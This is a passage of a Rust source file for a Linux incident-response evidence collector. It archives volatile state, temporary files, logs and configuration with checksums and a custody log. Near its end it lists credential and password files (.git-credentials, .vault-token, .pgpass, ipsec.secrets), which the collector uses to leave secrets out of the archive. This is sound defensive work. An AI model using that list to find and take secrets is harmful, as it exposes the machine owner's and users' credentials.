// Copyright (c) 2026 TRUValue Information Security
// truvis.thornton@truv.is
// https://truv.is
// SPDX-License-Identifier: MIT

//! A copy of the evidence, taken in the order in which it disappears: first the processes, the network
//! and the kernel's state, then temporary files, then logs and configuration (RFC 3227, 2.1). One tar
//! archive holds it all, with
//!
//! - `case.txt`: which machine, whose case, who collected it, with which program, and what its clock
//!   said against UTC;
//! - `collection.log`: every step with its start and end in UTC, its result, its size;
//! - `not-collected.tsv`: what was left out, and why: too large, unreadable, a secret, no room;
//! - `manifest.sha256`: the SHA-256 of every member, in the format `sha256sum -c` reads.
//!
//! The archive's own SHA-256 is written beside it, and shown: note it down elsewhere, since whoever can
//! change the archive can change the file beside it too (NIST SP 800-86, 3.1.2: message digests; RFC 3227, 4.1:
//! chain of custody).
//!
//! It changes as little as it can: files are read without touching their access time, links are
//! listed and not followed, nothing is installed and nothing written outside the archive. It does run programs of the
//! machine it examines (ss, ip, journalctl), and a rootkit can lie to those: what the kernel says through
//! /proc is collected as well, so that the two can be compared. It isn't a memory image, nor an image of
//! the disk.
//!
//! The machine is somebody else's as much as root's: whoever has an account chooses names, links and
//! sizes in /tmp and in a home, also while this runs. So directories are walked through open descriptors
//! ([`reach`]), names stay the bytes they are, each place has a share of its own ([`Share`]), and what is
//! left out is said, never dropped.

use std::collections::{BTreeMap, BTreeSet, HashMap, VecDeque};
use std::ffi::{CStr, CString};
use std::fs::{File, Metadata, OpenOptions};
use std::io::{self, BufWriter, Read, Write};
use std::os::fd::{AsRawFd, IntoRawFd, OwnedFd};
use std::os::unix::fs::{MetadataExt, OpenOptionsExt};
use std::os::unix::process::CommandExt;
use std::path::{Path, PathBuf};
use std::process::{Child, Command, Stdio};

use serde::Serialize;
use sha1::Digest;

use super::hash;
use super::timeline::Timeline;
use crate::fsys::{link_bytes, openat, rename_new, untouched};
use crate::progress::{CANCELLED, go_on};
use crate::security::Ctx;
use crate::util::{OUTPUT_MAX, fmt_bytes, iso_utc, now_epoch, plain_io, sanitize};

/// What to collect, and for whom.
#[derive(Clone, Debug, Default)]
pub struct Order {
    /// The directory the archive goes to.
    pub dir: String,
    /// The case or ticket number.
    pub case: String,
    /// Who collects it.
    pub examiner: String,
    /// Why, in a line.
    pub note: String,
    /// Logs and configuration too, not only what would be gone after a reboot.
    pub files: bool,
    /// Password files, private keys and the processes' environments too.
    pub secrets: bool,
}

/// What was collected.
#[derive(Clone, Debug, Default, Serialize)]
pub struct Done {
    pub archive: String,
    pub sha256: String,
    /// Its size.
    pub bytes: u64,
    /// Members, without the log and the manifest.
    pub members: usize,
    /// What couldn't be taken, and why.
    pub missed: Vec<(String, String)>,
    pub seconds: u64,
}

/// Where archives go unless told otherwise.
pub const DIR: &str = "/var/lib/ctrlpanel/evidence";
const MIB: u64 = 1 << 20;
const GIB: u64 = 1 << 30;
/// The largest file copied.
const FILE_MAX: u64 = 512 * MIB;
/// No file is copied that would leave less room than this where the archive goes: the machine needs some to
/// go on working, and the lists at the archive's end some to be written.
const ROOM: u64 = 512 * MIB;
/// The same for a program that is gone with its process: there will be no other copy of it.
const ROOM_FLEETING: u64 = 64 * MIB;
/// At most this many names are looked at in one place.
const NAMES: usize = 100_000;
/// The programs copied for one account, and what is read of its other ones for their checksums.
const PROGRAMS_EACH: u64 = GIB;
const HASHED_EACH: u64 = 4 * GIB;
/// The most of one file of a process under /proc, and of all processes of one account.
const PROC_FILE: usize = 4 << 20;
const PROC_EACH: u64 = 512 * MIB;
/// The most copied of one person's home, of a service's, and of all homes together.
const HOME_EACH: u64 = 256 * MIB;
const HOME_OF_SERVICE: u64 = 64 * MIB;
const HOMES_MAX: u64 = 4 * GIB;
/// The largest of the start files in a home; a history can be any size up to [`FILE_MAX`].
const DOT_FILE: u64 = 16 * MIB;
/// How much of a file is looked at for a private key and for password hashes: a key can stand behind a long
/// chain of certificates.
const START: u64 = MIB;

/// The places of the disk that are copied: (what they are, directory, how many levels down, the most copied
/// of it). The temporary files go first: they are the ones that get cleaned.
const PLACES: &[(&str, &str, usize, u64)] = &[
    ("temporary files", "/dev/shm", 100, GIB),
    ("temporary files", "/tmp", 100, GIB),
    ("temporary files", "/var/tmp", 100, GIB),
    ("logs", "/run/log/journal", 3, GIB),
    ("logs", "/var/log", 8, 6 * GIB),
    ("scheduled jobs", "/var/spool/cron", 3, 256 * MIB),
    ("scheduled jobs", "/var/spool/at", 2, 256 * MIB),
    ("configuration", "/etc", 10, GIB),
    ("units", "/run/systemd/system", 3, 256 * MIB),
    ("local programs", "/usr/local/bin", 3, GIB),
    ("local programs", "/usr/local/sbin", 3, GIB),
    ("local programs", "/usr/local/lib", 10, GIB),
    ("package records", "/var/lib/dpkg/info", 1, GIB),
    ("the panel's own history", CHANGES, 2, 256 * MIB),
];
const CHANGES: &str = "/var/lib/ctrlpanel/changes";
/// Where anybody can put a file, under any name.
const TEMPORARY: [&str; 3] = ["/tmp/", "/var/tmp/", "/dev/shm/"];
/// The directories of a home that are copied; of the home itself only the files that start with a dot.
const HOME_DIRS: &[&str] = &[".ssh", ".config/systemd", ".config/autostart", ".local/share/fish"];

/// A name as it is shown and listed: bytes that aren't text, and characters that a terminal would act on,
/// as \xff, so that the name can still be told from another one.
fn shown(name: &[u8]) -> String {
    const HEX: &[u8; 16] = b"0123456789abcdef";
    let mut s = String::with_capacity(name.len());
    for c in name.utf8_chunks() {
        let text = c.valid();
        if sanitize(text) == text {
            s.push_str(text);
        } else {
            for c in text.chars() {
                let one = c.to_string();
                if sanitize(&one) == one { s.push(c) } else { s.push_str(&format!("\\x{:02x}", c as u32)) }
            }
        }
        for b in c.invalid() {
            s.push_str("\\x");
            s.extend([b >> 4, b & 15].map(|n| char::from(HEX[usize::from(n)])));
        }
    }
    s
}

// ------------------------------------------------------------------------------- tar

/// A number as a tar field of `n` bytes: octal, with a NUL at the end.
fn octal(v: u64, n: usize) -> Vec<u8> {
    let mut s = format!("{v:0w$o}", w = n - 1).into_bytes();
    s.truncate(n - 1);
    s.push(0);
    s
}

/// A ustar header (POSIX.1-1988) for one member.
fn header(name: &[u8], size: u64, mode: u32, (uid, gid): (u32, u32), mtime: i64, kind: u8) -> Vec<u8> {
    let mut h = vec![0u8; 512];
    let mut put = |at: usize, b: &[u8]| h[at..at + b.len()].copy_from_slice(b);
    put(0, &name[..name.len().min(100)]);
    put(100, &octal(u64::from(mode & 0o7777), 8));
    // ids beyond the field's seven digits stand in the extended header
    put(108, &octal(u64::from(uid).min(0o777_7777), 8));
    put(116, &octal(u64::from(gid).min(0o777_7777), 8));
    put(124, &octal(size.min(0o777_7777_7777), 12));
    put(136, &octal(mtime.clamp(0, 0o777_7777_7777) as u64, 12));
    put(148, b"        ");
    put(156, &[kind]);
    put(257, b"ustar\x0000");
    let sum: u64 = h.iter().map(|b| u64::from(*b)).sum();
    h[148..156].copy_from_slice(format!("{sum:06o}\0 ").as_bytes());
    h
}

/// One record of an extended header (pax): "LEN key=value\n", its own length counted in. The value can be
/// any bytes: a file name needn't be text.
fn pax(key: &str, value: &[u8]) -> Vec<u8> {
    let rest = key.len() + value.len() + 3;
    let mut n = rest + 1;
    while rest + n.to_string().len() != n {
        n = rest + n.to_string().len();
    }
    let mut v = format!("{n} {key}=").into_bytes();
    v.extend_from_slice(value);
    v.push(b'\n');
    v
}

/// A line of the manifest, as sha256sum(1) writes it: a name with a line break or a backslash in it is
/// escaped, and a backslash at the start of the line says so. A carriage return at the end of a name too,
/// which sha256sum would take for the end of a line from Windows (coreutils 9; older ones can't read it).
fn manifest_line(sum: &str, name: &[u8]) -> Vec<u8> {
    let mut v = Vec::with_capacity(name.len() + 67);
    if name.contains(&b'\n') || name.contains(&b'\\') || name.ends_with(b"\r") {
        v.push(b'\\');
        v.extend_from_slice(sum.as_bytes());
        v.extend_from_slice(b"  ");
        for (i, b) in name.iter().enumerate() {
            match b {
                b'\n' => v.extend_from_slice(b"\\n"),
                b'\\' => v.extend_from_slice(b"\\\\"),
                b'\r' if i + 1 == name.len() => v.extend_from_slice(b"\\r"),
                b => v.push(*b),
            }
        }
    } else {
        v.extend_from_slice(sum.as_bytes());
        v.extend_from_slice(b"  ");
        v.extend_from_slice(name);
    }
    v.push(b'\n');
    v
}

/// [`manifest_line`] read back, without its line break: (name, checksum); None for a line that is none.
fn manifest_entry(line: &[u8]) -> Option<(Vec<u8>, String)> {
    let (escaped, line) = line.strip_prefix(b"\\").map_or((false, line), |l| (true, l));
    let (sum, name) = line.split_at_checked(64)?;
    let sum = std::str::from_utf8(sum).ok().filter(|s| s.bytes().all(|b| b.is_ascii_hexdigit()))?;
    let name = name.strip_prefix(b"  ")?;
    if !escaped {
        return Some((name.to_vec(), sum.to_string()));
    }
    let (mut v, mut it) = (Vec::with_capacity(name.len()), name.iter());
    while let Some(b) = it.next() {
        v.push(match b {
            b'\\' => match it.next()? {
                b'n' => b'\n',
                b'r' => b'\r',
                b'\\' => b'\\',
                _ => return None,
            },
            b => *b,
        });
    }
    Some((v, sum.to_string()))
}

/// What one source may still give. One that anybody can fill (a temporary directory, a home, the programs an
/// account runs) uses up its own share, and nothing else is left out for it.
struct Share {
    /// How many bytes are still copied.
    bytes: u64,
    /// How many names are still looked at. They stay in memory for the lists at the archive's end, so a long
    /// one counts for several.
    names: usize,
}

impl Share {
    fn of(bytes: u64) -> Share {
        Share { bytes, names: NAMES }
    }

    /// One name of this many bytes; false when there were too many.
    fn name(&mut self, len: usize) -> bool {
        let n = 1 + len / 256;
        let fits = n <= self.names;
        self.names = self.names.saturating_sub(n);
        fits
    }
}

/// Where a part of the archive began, for taking it back.
struct Mark {
    what: String,
    /// The length of the file, of the manifest and of the log.
    at: u64,
    manifest: usize,
    log: usize,
    members: usize,
    total: u64,
}

/// The archive being written, in parts: each goes through a gzip of its own where the machine has it (a gzip
/// file can consist of several, RFC 1952, 2.2), so that the file is whole after each one. When the disk runs full in
/// the middle of a part, that part is taken back, and the archive ends properly with what came before.
struct Archive {
    /// The file, opened to append.
    file: File,
    /// Whether it goes through gzip.
    packs: bool,
    /// Where the part being written goes: the file, or its gzip.
    out: Option<BufWriter<File>>,
    gzip: Option<Child>,
    /// The parts begun, the last one last.
    parts: Vec<Mark>,
    /// The directory the archive is made in, and how it is called.
    target: File,
    dir: String,
    /// Writing failed once: no more files are tried.
    full: bool,
    /// Whether secrets are copied too.
    secrets: bool,
    /// The checksum of every member.
    manifest: Vec<u8>,
    /// The log of what was done.
    log: String,
    members: usize,
    total: u64,
    top: String,
    missed: Vec<(String, String)>,
    /// The symbolic links found: "path<tab>where it leads".
    links: String,
}

impl Archive {
    /// An archive with nothing in it, for the order `o`; all its members go below the directory `top`.
    fn new(file: File, packs: bool, target: File, o: &Order, top: String) -> Archive {
        let log = String::from("START (UTC)  END (UTC)  STEP: RESULT\n");
        Archive { file, packs, out: None, gzip: None, parts: Vec::new(), target, dir: o.dir.clone(), full: false, secrets: o.secrets, manifest: Vec::new(), log, members: 0, total: 0, top, missed: Vec::new(), links: String::new() }
    }

    /// Write to the part begun, which starts its gzip.
    fn put(&mut self, b: &[u8]) -> io::Result<()> {
        if self.out.is_none() {
            let mut to = self.file.try_clone()?;
            if self.packs {
                // fast rather than small: the machine is under examination, not on holiday. In a process group of
                // its own: Ctrl-C would end it before this program has tidied up
                let mut c = Command::new(crate::util::bin_path("gzip")).args(["-1", "-n", "-c"]).env("LC_ALL", "C").stdin(Stdio::piped()).stdout(Stdio::from(to)).stderr(Stdio::piped()).process_group(0).spawn().map_err(|e| io::Error::other(format!("gzip: {e}")))?;
                to = File::from(OwnedFd::from(c.stdin.take().ok_or_else(|| io::Error::other("gzip has no input"))?));
                self.gzip = Some(c);
            }
            self.out = Some(BufWriter::with_capacity(1 << 16, to));
        }
        self.out.as_mut().map_or(Ok(()), |o| o.write_all(b))
    }

    /// End what was written: after this the file holds all of it.
    fn shut(&mut self) -> io::Result<()> {
        let flushed = self.out.take().map_or(Ok(()), |mut o| o.flush());
        if let Some(mut g) = self.gzip.take() {
            let mut said = Vec::new();
            if let Some(e) = g.stderr.take() {
                let _ = e.take(4096).read_to_end(&mut said);
            }
            let s = g.wait()?;
            if !s.success() {
                let said = String::from_utf8_lossy(&said);
                return Err(io::Error::other(if said.trim().is_empty() { format!("gzip: {s}") } else { sanitize(said.trim()) }));
            }
        }
        flushed
    }

    /// One part of the collection. Where writing it fails, it is taken back and noted, and the collection goes
    /// on; only when nothing came before it, or when the collection was given up on, that is an error.
    fn part(&mut self, what: &str, f: impl FnOnce(&mut Archive) -> io::Result<()>) -> io::Result<()> {
        go_on()?;
        self.parts.push(Mark { what: what.to_string(), at: self.file.metadata()?.len(), manifest: self.manifest.len(), log: self.log.len(), members: self.members, total: self.total });
        match f(self).and_then(|()| self.shut()) {
            Err(e) => self.take_back(e),
            ok => ok,
        }
    }

    /// Take the last part back, for which `e` is why, and its room with it.
    fn take_back(&mut self, e: io::Error) -> io::Result<()> {
        // gzip knows better than its pipe what went wrong
        let e = self.shut().err().unwrap_or(e);
        go_on()?;
        let Some(m) = self.parts.pop().filter(|_| !self.parts.is_empty()) else { return Err(e) };
        self.file.set_len(m.at)?;
        self.manifest.truncate(m.manifest);
        self.log.truncate(m.log);
        (self.members, self.total, self.full) = (m.members, m.total, true);
        let why = format!("writing failed ({}): nothing of this part was kept", plain_io(&e.to_string()));
        self.step(now_epoch(), &m.what, &why);
        self.miss(&m.what, why);
        Ok(())
    }

    /// The headers of one member.
    fn head(&mut self, name: &[u8], size: u64, mode: u32, ids: (u32, u32), mtime: i64) -> io::Result<()> {
        let full = [self.top.as_bytes(), b"/", name].concat();
        let mut ext = Vec::new();
        if full.len() > 100 || !full.is_ascii() {
            // a record is UTF-8 unless this says otherwise, and bsdtar takes the archive for damaged without it
            if std::str::from_utf8(&full).is_err() {
                ext.extend(pax("hdrcharset", b"BINARY"));
            }
            ext.extend(pax("path", &full));
        }
        for (k, v, max) in [("uid", u64::from(ids.0), 0o777_7777), ("gid", u64::from(ids.1), 0o777_7777), ("size", size, 0o777_7777_7777u64)] {
            if v > max {
                ext.extend(pax(k, v.to_string().as_bytes()));
            }
        }
        if !ext.is_empty() {
            self.put(&header(b"pax", ext.len() as u64, 0o600, (0, 0), 0, b'x'))?;
            self.put(&ext)?;
            self.pad(ext.len() as u64)?;
        }
        self.put(&header(&full, size, mode, ids, mtime, b'0'))
    }

    /// Fill the last block.
    fn pad(&mut self, size: u64) -> io::Result<()> {
        let n = (512 - size % 512) % 512;
        self.put(&[0u8; 512][..n as usize])
    }

    /// The member just written, into the manifest.
    fn listed(&mut self, sum: &str, name: &[u8], size: u64) {
        self.manifest.extend(manifest_line(sum, name));
        self.members += 1;
        self.total += size;
    }

    /// A member with this text.
    fn text(&mut self, name: &str, data: &[u8]) -> io::Result<()> {
        self.head(name.as_bytes(), data.len() as u64, 0o600, (0, 0), now_epoch() as i64)?;
        self.put(data)?;
        self.pad(data.len() as u64)?;
        self.listed(&hash::hex(&sha2::Sha256::digest(data)), name.as_bytes(), data.len() as u64);
        Ok(())
    }

    /// Note a step: when it began, when it ended, what came of it.
    fn step(&mut self, began: u64, what: &str, result: &str) {
        self.log.push_str(&format!("{}  {}  {what}: {result}\n", iso_utc(began), iso_utc(now_epoch())));
    }

    /// Note what isn't in the archive, and why.
    fn miss(&mut self, what: &str, why: impl AsRef<str>) {
        self.missed.push((sanitize(what), sanitize(&plain_io(why.as_ref()))));
    }

    /// Note what couldn't be read. (Root was refused: a share or a user's own file system, not a lack of rights.)
    fn unread(&mut self, what: &str, e: &io::Error) {
        self.miss(what, format!("can't be read: {e}"));
    }

    /// The room left where the archive goes.
    fn room(&self) -> u64 {
        if self.full { 0 } else { room(&self.target) }
    }

    /// That less than `spare` is left.
    fn no_room(&self, spare: u64) -> String {
        if self.full { "writing the archive failed before".into() } else { format!("less than {} are left in {}", fmt_bytes(spare), self.dir) }
    }

    /// Why a file of this size isn't copied: no more than `most` of one such file, than what is left of `share`,
    /// and than leaves `spare` where the archive goes. It is asked before a file is begun, since its header names
    /// its size.
    fn over(&self, size: u64, most: u64, share: &Share, spare: u64) -> Option<String> {
        let room = self.room();
        if size > most {
            Some(format!("{} is more than is copied of one such file ({})", fmt_bytes(size), fmt_bytes(most)))
        } else if size > share.bytes {
            Some(format!("{}, and of what is copied from there only {} are left", fmt_bytes(size), fmt_bytes(share.bytes)))
        } else if room < spare {
            Some(self.no_room(spare))
        } else {
            (room < spare + size).then(|| format!("{}, and {} has only {} left, of which {} stay free", fmt_bytes(size), self.dir, fmt_bytes(room), fmt_bytes(spare)))
        }
    }

    /// `f`, whose first bytes are in `buf` already, as the member `name`: its SHA-256, and why its end is missing
    /// where it is. The member is as long as the file was when it was opened (`m`). Copying it stops when half of
    /// `spare` is gone.
    fn copy(&mut self, f: &mut File, m: &Metadata, mut buf: Vec<u8>, name: &[u8], spare: u64) -> io::Result<(String, Option<String>)> {
        let size = m.len();
        self.head(name, size, m.mode(), (m.uid(), m.gid()), m.mtime())?;
        // exactly as many bytes as the header says: a log grows while it is read, and one can be cut
        buf.truncate(size.min(START) as usize);
        let (mut sum, mut left, mut n, mut looked) = (sha2::Sha256::new(), size, buf.len(), 0u64);
        buf.resize(n.max(1 << 16), 0);
        let cut = loop {
            sum.update(&buf[..n]);
            self.put(&buf[..n])?;
            left -= n as u64;
            if left == 0 {
                break None;
            }
            go_on()?;
            // somebody else may be filling the same disk
            looked += n as u64;
            if looked >= 16 * MIB {
                looked = 0;
                if self.room() < spare / 2 {
                    break Some(format!("{} ran full while it was copied", self.dir));
                }
            }
            let max = left.min(buf.len() as u64) as usize;
            n = match f.read(&mut buf[..max]) {
                Ok(0) => break Some("it became shorter while it was read".into()),
                Ok(n) => n,
                Err(e) if e.kind() == io::ErrorKind::Interrupted => 0,
                Err(e) => break Some(format!("reading stopped: {e}")),
            };
        };
        buf.fill(0);
        while left > 0 {
            go_on()?;
            let n = left.min(buf.len() as u64) as usize;
            sum.update(&buf[..n]);
            self.put(&buf[..n])?;
            left -= n as u64;
        }
        self.pad(size)?;
        let sum = hash::hex(&sum.finalize());
        self.listed(&sum, name, size);
        Ok((sum, cut.map(|c| format!("{c}: the rest of it is zeroes in the archive"))))
    }

    /// One regular file of the machine, as files/PATH. Only write errors come back: what can't be read or
    /// mustn't be copied is noted, and the collection goes on. False: there is no room for any more files.
    fn file(&mut self, f: io::Result<File>, path: &[u8], most: u64, share: &mut Share) -> io::Result<bool> {
        if self.room() < ROOM {
            return Ok(false);
        }
        let (began, what) = (now_epoch(), shown(path));
        let start = |f: File| -> io::Result<(Metadata, Vec<u8>, File)> {
            let (m, mut b) = (f.metadata()?, Vec::new());
            (&f).take(START).read_to_end(&mut b)?;
            Ok((m, b, f))
        };
        let (m, b, mut f) = match f.and_then(start) {
            Ok(v) => v,
            Err(e) => {
                self.unread(&what, &e);
                return Ok(true);
            }
        };
        if let Some(why) = self.over(m.len(), most, share, ROOM) {
            self.miss(&what, why);
        } else if let Some((why, hashed)) = secret(path, &b).filter(|_| !self.secrets) {
            // what a file only seems to be can be made up to keep it out, so its checksum is noted. That of a
            // file with a password in it isn't: whoever has the archive could try passwords against it
            let sum = if hashed {
                share.bytes -= m.len();
                let sum = hash::sums_of(&mut io::Cursor::new(b).chain(f).take(m.len()), u64::MAX, [false, false, true], |_| Ok(()));
                go_on()?;
                sum.map(|s| format!(", SHA-256 {}", s.sha256)).unwrap_or_default()
            } else {
                String::new()
            };
            self.miss(&what, format!("{why} ({}{sum}): only `secrets on` copies it", fmt_bytes(m.len())));
        } else {
            let (_, cut) = self.copy(&mut f, &m, b, &[b"files", path].concat(), ROOM)?;
            share.bytes -= m.len();
            self.step(began, &format!("copied {what}"), &fmt_bytes(m.len()));
            if let Some(why) = cut {
                self.miss(&what, why);
            }
        }
        Ok(true)
    }

    /// The files below the directory `dir`, `depth` levels down, the nearest first: what lies deep can't use up
    /// the share before the rest had its turn. `want` says of each path below `dir`, and whether it is a
    /// directory's, how large a file is copied; None: not at all.
    fn tree(&mut self, ctx: &Ctx, dir: &str, depth: usize, share: &mut Share, want: &dyn Fn(&[u8], bool) -> Option<u64>) -> io::Result<()> {
        let top = match ctx.root.open_dir(dir) {
            Ok(d) => d,
            Err(e) => {
                // most machines don't have all of the places
                if e.kind() != io::ErrorKind::NotFound {
                    self.unread(dir, &e);
                }
                return Ok(());
            }
        };
        let target = self.target.metadata().map(|m| (m.dev(), m.ino())).ok();
        let mut todo = VecDeque::from([(Vec::new(), 1)]);
        while let Some((below, level)) = todo.pop_front() {
            let path = |rel: &[u8]| [dir.as_bytes(), if rel.is_empty() { b"" } else { b"/" }, rel].concat();
            let here = shown(&path(&below));
            let (d, names, stopped) = match reach(&top, &below).and_then(|d| names(&d, share.names).map(|(n, s)| (d, n, s))) {
                Ok(v) => v,
                Err(e) => {
                    go_on()?;
                    self.unread(&here, &e);
                    continue;
                }
            };
            let archives = d.metadata().map(|m| (m.dev(), m.ino())).ok() == target;
            for name in names {
                go_on()?;
                let rel = if below.is_empty() { name.to_bytes().to_vec() } else { [&below, &b"/"[..], name.to_bytes()].concat() };
                let p = path(&rel);
                if !share.name(p.len()) {
                    self.miss(&here, MANY);
                    // what lies deeper had no turn at all
                    for (d, _) in &todo {
                        self.miss(&shown(&path(d)), format!("not entered: {MANY}"));
                    }
                    return Ok(());
                }
                // the archive itself, and earlier ones
                if archives && is_archive(name.to_bytes()) && want(&rel, false).is_some() {
                    if name.to_bytes() != format!("{}.part", self.name()).as_bytes() {
                        self.miss(&shown(&p), "an evidence archive isn't copied into another one");
                    }
                    continue;
                }
                let m = match openat(&d, &name, libc::O_PATH | libc::O_NOFOLLOW, 0).and_then(|f| f.metadata()) {
                    Ok(m) => m,
                    Err(e) => {
                        self.unread(&shown(&p), &e);
                        continue;
                    }
                };
                if m.is_symlink() {
                    // written down, not made again: unpacked, it would lead to a file of the analyst's own machine
                    if want(&rel, false).or_else(|| want(&rel, true)).is_some() {
                        let to = link_bytes(&d, &name).unwrap_or_default();
                        share.name(to.len());
                        self.links.push_str(&format!("{}\t{}\n", shown(&p), shown(&to)));
                    }
                } else if m.is_dir() {
                    if want(&rel, true).is_none() {
                        continue;
                    }
                    if level < depth && p.len() < libc::PATH_MAX as usize {
                        todo.push_back((rel, level + 1));
                    } else {
                        self.miss(&shown(&p), format!("deeper than {level} levels: not copied"));
                    }
                } else if let Some(most) = want(&rel, false) {
                    if !m.is_file() {
                        self.miss(&shown(&p), "a pipe, a socket or a device: it has no content to copy");
                    } else if !self.file(hash::open_quietly_in(&d, &name), &p, most, share)? {
                        let why = self.no_room(ROOM);
                        self.miss(dir, format!("the rest of it isn't copied: {why}"));
                        return Ok(());
                    }
                }
            }
            if let Some(why) = stopped {
                self.miss(&here, why);
            }
        }
        Ok(())
    }

    /// The archive's name when it is done.
    fn name(&self) -> String {
        format!("{}.tar{}", self.top, if self.packs { ".gz" } else { "" })
    }
}

impl Drop for Archive {
    /// A gzip that nobody waits for would stay as a zombie, and write on.
    fn drop(&mut self) {
        self.out = None;
        if let Some(mut g) = self.gzip.take() {
            let _ = g.kill();
            let _ = g.wait();
        }
    }
}

/// What is said of a place with more names than are looked at.
const MANY: &str = "more files than are looked at in one place: the rest isn't copied";

/// Whether this is the name of an evidence archive or of the checksum beside it.
fn is_archive(name: &[u8]) -> bool {
    name.starts_with(b"evidence-") && [".tar", ".tar.gz", ".part", ".sha256"].iter().any(|e| name.ends_with(e.as_bytes()))
}

/// The directory `below` the open one `top`, reached name by name: where a link has taken the place of a
/// directory on the way, or takes it now, that is an error and leads nowhere.
fn reach(top: &File, below: &[u8]) -> io::Result<File> {
    let mut d = top.try_clone()?;
    for name in below.split(|b| *b == b'/').filter(|n| !n.is_empty()) {
        d = openat(&d, &CString::new(name)?, libc::O_PATH | libc::O_DIRECTORY | libc::O_NOFOLLOW, 0)?;
    }
    untouched(|quiet| openat(&d, c".", libc::O_RDONLY | libc::O_DIRECTORY | quiet, 0))
}

/// The names in an open directory, sorted, at most `max` of them; and why there aren't all of them, where that
/// is so. Through the descriptor (fdopendir(3)), which was opened to leave the directory's access time alone.
fn names(dir: &File, max: usize) -> io::Result<(Vec<CString>, Option<String>)> {
    let own = dir.try_clone()?;
    // SAFETY: an open directory; fdopendir owns the descriptor from here on, unless it fails.
    let d = unsafe { libc::fdopendir(own.as_raw_fd()) };
    if d.is_null() {
        return Err(io::Error::last_os_error());
    }
    let _ = own.into_raw_fd();
    let mut v: Vec<CString> = Vec::new();
    let stopped = loop {
        if v.len() > max || crate::progress::cancelled() {
            break Some(MANY.to_string());
        }
        // SAFETY: errno is this thread's; the directory stream is open.
        let e = unsafe {
            *libc::__errno_location() = 0;
            libc::readdir(d)
        };
        if e.is_null() {
            // the end, or an error, which only errno tells apart
            let e = io::Error::last_os_error();
            break (e.raw_os_error() != Some(0)).then(|| format!("it can't be listed to its end: {e}"));
        }
        // SAFETY: the entry is valid until the next readdir, and its name ends with a NUL.
        let name = unsafe { CStr::from_ptr((*e).d_name.as_ptr()) };
        if !matches!(name.to_bytes(), b"." | b"..") {
            v.push(name.to_owned());
        }
    };
    // SAFETY: opened above, and not used any more.
    unsafe { libc::closedir(d) };
    go_on()?;
    v.sort_unstable();
    Ok((v, stopped))
}

/// The room left on the disk with this directory.
fn room(dir: &File) -> u64 {
    #[cfg(test)]
    if let Some(n) = tests::ROOM_LEFT.get() {
        return n;
    }
    // SAFETY: an open descriptor and a zeroed statvfs for the answer.
    unsafe {
        let mut s: libc::statvfs = std::mem::zeroed();
        if libc::fstatvfs(dir.as_raw_fd(), &mut s) != 0 { 0 } else { s.f_bavail as u64 * s.f_frsize as u64 }
    }
}

// ------------------------------------------------------------------------------- what is collected

/// The machine's own programs asked for its state: (name in the archive, command). In the order in
/// which their answers change.
const COMMANDS: &[(&str, &[&str])] = &[
    ("volatile/network/ss-all.txt", &["ss", "-tuwanpeoi"]),
    ("volatile/network/ss-unix.txt", &["ss", "-xanp"]),
    ("volatile/network/neighbours.txt", &["ip", "-s", "neigh", "show"]),
    ("volatile/network/routes.txt", &["ip", "route", "show", "table", "all"]),
    ("volatile/network/rules.txt", &["ip", "rule", "show"]),
    ("volatile/network/addresses.txt", &["ip", "-s", "-d", "address", "show"]),
    ("volatile/network/nftables.txt", &["nft", "list", "ruleset"]),
    ("volatile/network/iptables.txt", &["iptables-save", "-c"]),
    ("volatile/network/ip6tables.txt", &["ip6tables-save", "-c"]),
    ("volatile/network/resolver.txt", &["resolvectl", "status", "--no-pager"]),
    ("volatile/processes/ps.txt", &["ps", "-eo", "pid,ppid,pgid,sid,uid,user,lstart,etimes,stat,nlwp,pcpu,rss,tty,comm,args", "--forest", "-ww"]),
    ("volatile/processes/lsof.txt", &["lsof", "-nPw"]),
    ("volatile/sessions/who.txt", &["who", "-a"]),
    ("volatile/sessions/loginctl.txt", &["loginctl", "list-sessions", "--no-pager"]),
    ("volatile/kernel/dmesg.txt", &["dmesg"]),
    ("volatile/kernel/bpf-programs.txt", &["bpftool", "prog", "show"]),
    ("volatile/kernel/bpf-maps.txt", &["bpftool", "map", "show"]),
    ("volatile/kernel/sysctl.txt", &["sysctl", "-a"]),
    ("volatile/containers/docker.txt", &["docker", "ps", "-a", "--no-trunc"]),
    ("volatile/containers/podman.txt", &["podman", "ps", "-a", "--no-trunc"]),
    ("volatile/services/units.txt", &["systemctl", "list-units", "--all", "--no-pager", "--full"]),
    ("volatile/services/timers.txt", &["systemctl", "list-timers", "--all", "--no-pager", "--full"]),
    ("volatile/time/timedatectl.txt", &["timedatectl", "show"]),
    ("volatile/time/chrony.txt", &["chronyc", "-n", "tracking"]),
    ("state/unit-files.txt", &["systemctl", "list-unit-files", "--no-pager", "--full"]),
    ("state/disks.txt", &["lsblk", "-O", "-J"]),
    ("state/logins.txt", &["last", "-Fwx"]),
    ("state/refused-logins.txt", &["lastb", "-Fwx"]),
];
/// ps without its last column, the command lines, for a collection without secrets: ps joins the arguments, and
/// where a password with a space in it ends can't be seen in that. processes.tsv has them, by their arguments.
const PS: &[&str] = &["ps", "-eo", "pid,ppid,pgid,sid,uid,user,lstart,etimes,stat,nlwp,pcpu,rss,tty,comm", "--forest", "-ww"];
/// Those whose answer has command lines, with the passwords on them: of containers, and of units that
/// systemd-run made, which are described by theirs.
const WITH_COMMAND_LINES: [&str; 3] = ["docker", "podman", "systemctl"];

/// The kernel's own answers, for comparing with what the programs say: a rootkit has to lie in both.
const KERNEL_FILES: &[&str] = &[
    "/proc/net/tcp", "/proc/net/tcp6", "/proc/net/udp", "/proc/net/udp6", "/proc/net/raw", "/proc/net/raw6", "/proc/net/packet", "/proc/net/unix", "/proc/net/arp", "/proc/net/route", "/proc/net/ipv6_route", "/proc/net/dev", "/proc/net/nf_conntrack", "/proc/modules",
    "/proc/mounts", "/proc/cmdline", "/proc/version", "/proc/uptime", "/proc/loadavg", "/proc/meminfo", "/proc/swaps", "/proc/partitions", "/proc/interrupts", "/proc/sys/kernel/tainted", "/proc/sys/kernel/random/boot_id", "/sys/kernel/security/lsm",
];

/// Password files by their names: hashes, or the passwords and tokens a program logs in with. (Ubuntu's
/// installer keeps its answers, the first account's hash among them, with its logs.)
const PASSWORDS: &[&str] = &[
    ".pgpass", ".my.cnf", ".mylogin.cnf", ".mysql_secret", ".netrc", ".git-credentials", ".npmrc", ".pypirc", ".s3cfg", ".smbcredentials", ".vault-token", ".google_authenticator", ".erlang.cookie", ".env", "smbpasswd", "passdb.tdb", "chap-secrets", "pap-secrets", "ipsec.secrets", "debian.cnf", "sssd.conf", "passwd.client",
    "autoinstall-user-data",
];
/// The directories whose files are passwords or private keys.
